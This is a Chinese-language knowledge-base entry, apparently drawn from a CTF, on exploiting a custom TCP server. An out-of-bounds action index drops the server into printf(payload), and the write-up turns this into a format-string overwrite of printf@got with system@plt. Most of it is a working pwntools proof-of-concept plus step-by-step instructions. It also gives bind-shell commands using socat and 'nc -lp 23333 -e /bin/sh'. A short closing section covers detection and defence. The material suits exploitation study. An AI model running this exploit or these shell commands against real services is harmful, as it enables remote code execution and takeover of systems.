---
id: binary-pwn-format-string-protocol-action-index-oob-fallback-printf-got-system-plt
title: 客户端/服务端协议 action 字段作函数指针表索引越界落入 printf 分支：64 位栈上格式串偏移 15，%hhn 逐字节改 printf@got 为 system@plt，再发负载即命令
type: scenario
domain: binary
path: binary/pwn/format-string
technique: protocol-action-index-oob-fallback-printf-got-system-plt
tags:
- pwn
- format-string
- amd64
- got
- hhn
- plt
- partial-relro
- protocol
- client-server
- socat
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1350
  verified_at: '2026-12-17T07:20:40+08:00'
  notes: 已对照原文与4张截图核对：协议 int32 data_len + int32 action + payload、process_message 以 action 索引函数指针表越界落 else 分支 printf(payload)、格式串栈上偏移 15、6 个 %hhn 升序改 printf@got.plt 为 system@plt（ljust(72)+p64 地址，slot 24~29）、二次发包 socat 正向 shell 均与原文及 gdb 截图一致；原文未写受影响版本，未设；无 CVE；无比赛名/题目名/flag 值。
url: /docs/binary/pwn/format-string/binary-pwn-format-string-protocol-action-index-oob-fallback-printf-got-system-plt/
draft: false
kb_aliases:
- 协议 action 越界进入格式化字符串
- 函数指针表索引越界 printf 分支
- client server 协议格式化字符串
- printf GOT 改 system@plt %hhn
- 网络服务格式化字符串 GOT 覆写
- 用 socat 起正向 shell
---

## 一句话结论

自定义 TCP 协议 `int32 data_len; int32 action; payload` 中，服务端把 `action` 直接当作函数指针表的索引（`rdx = send_data->action; rax = [table + rdx*8 + 8]`），把 `action` 填成越界值（如 3）使表项为 0，即落入 `else` 分支执行 `printf(payload)` 格式化字符串；No PIE + Partial RELRO 且程序已引用 `system`，用栈上偏移 15 的 6 个 `%hhn`（目标地址追加在 72 字节对齐处）把 `printf@got.plt` 改成 `system@plt`，再发一条同样的越界数据包、payload 直接是命令（如 `socat TCP-LISTEN:23333,reuseaddr,fork EXEC:"/bin/sh"`），`printf(payload)` 即 `system(payload)` 起正向 shell。

## 原理

- **协议格式**：client 的 `send_msg(fd, action, src, n)` 组包为 `int32 data_len; int32 action; payload`；login 的 payload 是 `uint8 user_len; uint8 pwd_len; user; passwd`。server 在 `handle_connections` 里读出 `a2` 结构后调用 `process_message(a1, a2)`。
- **action 索引函数指针表**：`process_message` 里 `v5 = *((_QWORD *)a2 + 1)` 是收到的 send_data；判断 `*(_QWORD *)&a2[2 * (*(unsigned int *)(v5 + 4) + 4LL) + 2]` 是否非零，非零则把它当函数指针调用（action=0 对应 login，1 对应其他功能，表在 `a2` 结构里，调试可见 0x405445 login、0x405c96 create_account）。汇编是 `mov edx, [rax+4]`（send_data->action）→ `add rdx, 4` → `mov rax, [rax+rdx*8+8]`。action 取大于已实现功能编号的值（如 3）时表项读出 0，进入 `else` 分支：先 `printf("Unauthorized Command for Client %i\n")`，再 `printf((const char *)(*(_QWORD *)(v4 + 8) + 8LL));`——把 payload 当格式串。
- **保护与目标**：server 为 amd64、No PIE、Partial RELRO、NX、Canary、FORTIFY（client 无 canary）。No PIE 使 `printf@got`/`system@plt` 地址固定；server 已引用 `system`，存在 `system@plt`，无需泄露 libc。
- **栈上格式串**：发 `action=3`、payload `aaaaaaaa.%p.%p...`，`%p` 输出 0x6161616161616161 位于第 15 个参数（调试中 `format: 0x6161616161616161` 对应 offset 15）。
- **GOT 覆写**：用 `%hhn` 按字节写 `printf@got.plt` 6 个字节为 `system@plt`：把 6 个 `(改写后字节值, 地址)` 按目标字节升序排序，每项 `%{delta}c%{offset+9+n}$hhn`（delta 为与当前计数差，负数加 256），格式串部分补 `a` 到 72 字节（9 个 8 字节槽，对应 slot 24~29）后追加 6 个 `p64(addr)`；`offset+9+n` 中的 9 来自地址追加位置距缓冲区起点 72 字节 = 9 槽。
- **第二次发包即命令**：GOT 改写后，再次发送 action=3 的数据包，payload 为命令字符串，`printf(payload)` 实际调用 `system(payload)`。反弹 shell/curl/wget 回传均未成功，改用 `socat TCP-LISTEN:23333,reuseaddr,fork EXEC:"/bin/sh"` 起正向 shell，攻击机 `nc <ip> 23333` 连上执行命令。

## 触发条件

- 网络服务从数据包中读 `action`/命令号并直接用作函数指针表索引，越界值未校验（表项为 0 时走入把用户负载当格式串的 `printf` 分支）。
- 能按协议构造原始数据包（`data_len`、`action` 在前，payload 紧随）。
- 目标为 No PIE（或已泄露基址）+ Partial RELRO（GOT 可写），且二进制中存在 `system@plt`（或可先泄露 libc）。
- 负载被读入栈上缓冲区，可用 `%p` 确定其位置参数偏移。

## 利用步骤

1. 分析 client 的 `send_msg` 得到包头：`p32(len(payload)) + p32(action) + payload`。
2. gdb 在 server 的 `process_message` 下断点，确认 `send_data->action` 作 `[table + action*8 + 8]` 索引，取越界值（示例 action=3）时表项为 0 落入 `printf(payload)` 分支。
3. 发 `action=3`、payload `'aaaaaaaa.' + '%p.'*18`，从输出中数出 payload 起始为第 15 个参数。
4. 取 `elf.got['printf']` 6 个字节地址、`elf.plt['system']` 对应字节为目标，按目标字节值升序生成 `%{delta}c%{offset+9+n}$hhn`，ljust(72,'a') 后拼 `p64(addr+x)`。
5. 发送该 payload（action=3），把 `printf@got` 改成 `system@plt`。
6. 再发一条 action=3、payload 为 `socat TCP-LISTEN:23333,reuseaddr,fork EXEC:"/bin/sh"\x00` 的包，然后 `nc <host> 23333` 连接正向 shell。

## PoC

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *
context.log_level = 'DEBUG'
elf = ELF('./server')
p = remote('172.30.0.2', 6210)

def send_payload(action, payload):
    p.send(p32(len(payload)) + p32(action) + payload)

payload = ''
byte = []
offset = 15
for x in range(6):
    a = elf.got['printf'] + x
    b = elf.plt['system'] >> 8 * x & 0xff
    byte.append((b, a))
byte.sort(key=lambda x: x[0], reverse=False)
count = 0
n = 0
for y in byte:
    tmp = y[0] - count
    if tmp < 0: tmp += 256
    if tmp == 0:
        payload += '%{}$hhn'.format(offset + 9 + n)
    else:
        payload += '%{}c%{}$hhn'.format(tmp, offset + 9 + n)
    count += tmp
    n += 1
payload = payload.ljust(72, 'a')
for z in byte:
    payload += p64(z[1])

send_payload(3, payload)
send_payload(3, 'socat TCP-LISTEN:23333,reuseaddr,fork EXEC:"/bin/sh"\x00')
p.close()
```

```text
# 攻击机连接正向 shell
$ nc <目标IP> 23333
```

## 变体与关联

- **格式化字符串 GOT 覆写通法**：[[binary-pwn-format-string-got-hijack]]。
- **64 位地址后置/对齐/升序写的布局细节**：[[binary-pwn-format-string-64bit-address-appended-align-ascending-write]]。
- **单次机会的双写与 fini_array 重启变体**：[[binary-pwn-format-string-single-shot-fini-array-restart-got-system-plt]]。
- **TCP 服务型栈溢出题**：[[ctf-pwn-tcp-server-fake-fd-gift-stack-pivot-orw]]。
- **反弹失败改正向 shell**：目标出站受限或缺少 curl/wget/python 时，把 payload 作为 `system` 参数执行 `socat TCP-LISTEN:...,fork EXEC:"/bin/sh"`，由攻击方主动连入；也可用 `nc -lp 23333 -e /bin/sh`。
- **定位技巧**：协议题的漏洞入口常藏在功能分发（action/opcode 索引）里，越界索引未命中处理函数时走默认/错误分支的 `printf`、日志格式化等，是格式化字符串的常见入口。

## 检测与防御

- 对 action/命令号做范围校验与白名单分发，越界直接断开；函数指针表查找返回 NULL 时不要回退到 `printf(user_input)`，应 `printf("%s", user_input)` 或直接拒绝。
- 编译加 `-Wformat-security -Werror=format-security -D_FORTIFY_SOURCE=2`；Full RELRO + PIE + Canary 作纵深防御。
- 检测：数据包中 `action` 超出已知功能编号；payload 含 `%<n>$hhn`/`%<n>c` 与大量 `a` 填充后跟非 ASCII 地址字节；进程调用 `socat`/`/bin/sh` 或监听新端口。
